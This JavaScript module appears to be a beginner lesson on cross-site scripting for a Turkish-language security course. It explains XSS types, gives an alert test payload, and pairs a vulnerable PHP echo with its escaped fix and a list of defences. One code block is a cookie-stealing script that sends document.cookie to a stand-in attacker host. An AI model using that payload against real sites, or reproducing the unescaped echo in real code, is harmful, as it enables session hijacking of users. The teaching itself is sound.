export const xss = {
  slug: 'xss',
  title: 'XSS (Cross-Site Scripting)',
  level: 'Beginner',
  readTime: '30 min',

  sections: [
    {
      type: 'text',
      content: `
Bir forumda okuduğunuz masum bir yorum,
arka planda tarayıcınızda çalışan bir saldırı olabilir.

XSS saldırıları, kullanıcının hiçbir şeye tıklamasına gerek kalmadan
tarayıcı üzerinde zararlı kodların çalıştırılmasını hedefler.
      `
    },

    {
      type: 'text',
      content: `
XSS (Cross-Site Scripting), saldırganın güvenilir bir web sitesine
kötü amaçlı istemci tarafı (client-side) scriptler enjekte etmesidir.

Tarayıcı, bu kodu sitenin kendi içeriği sanarak çalıştırır.
      `
    },

    {
      type: 'text',
      content: `
Bir XSS senaryosunda saldırgan:

• Zararlı JavaScript kodunu siteye bırakır  
• Kullanıcı sayfayı açar  
• Tarayıcı kodu otomatik çalıştırır  
• Session cookie saldırgana gönderilir  

Sonuç: Hesap ele geçirilir.
      `
    },

    {
      type: 'list',
      items: [
        'Stored XSS: Zararlı script veritabanına kaydedilir',
        'Reflected XSS: URL parametreleri üzerinden tetiklenir',
        'DOM-based XSS: Tamamen tarayıcı içinde gerçekleşir'
      ]
    },

    {
      type: 'code',
      language: 'html',
      content: `<script>alert('XSS Açığı Bulundu!');</script>`
    },

    {
      type: 'text',
      content: `
Bu kod bir input alanına yazıldığında
sayfa yenilendiğinde uyarı çıkıyorsa,
XSS açığı mevcuttur.
      `
    },

    {
      type: 'code',
      language: 'javascript',
      content: `
<script>
  new Image().src =
    "http://saldirgan-sitesi.com/log?c=" + document.cookie;
</script>
      `
    },

    {
      type: 'text',
      content: `
Bu yöntemle kurbanın oturum çerezi
saldırganın sunucusuna gönderilir.
      `
    },

    {
      type: 'code',
      language: 'php',
      content: `
$name = $_GET['name'];
echo "Hoş geldin, " . $name;
      `
    },

    {
      type: 'code',
      language: 'php',
      content: `
$name = $_GET['name'];
echo "Hoş geldin, " . htmlspecialchars($name, ENT_QUOTES, 'UTF-8');
      `
    },

    {
      type: 'list',
      items: [
        'Output Encoding uygula',
        'Content Security Policy (CSP) kullan',
        'HttpOnly flag ile cookie koruması sağla',
        'Girdi doğrulaması (Input Validation) yap'
      ]
    },

    {
      type: 'warning',
      content:
        'XSS testleri yalnızca yetkili ve eğitim amaçlı sistemlerde yapılmalıdır.'
    },

    {
      type: 'lab',
      template: 'dvwa',
      text: 'XSS konusunu DVWA lab ortamında pratik et'
    }
  ]
};
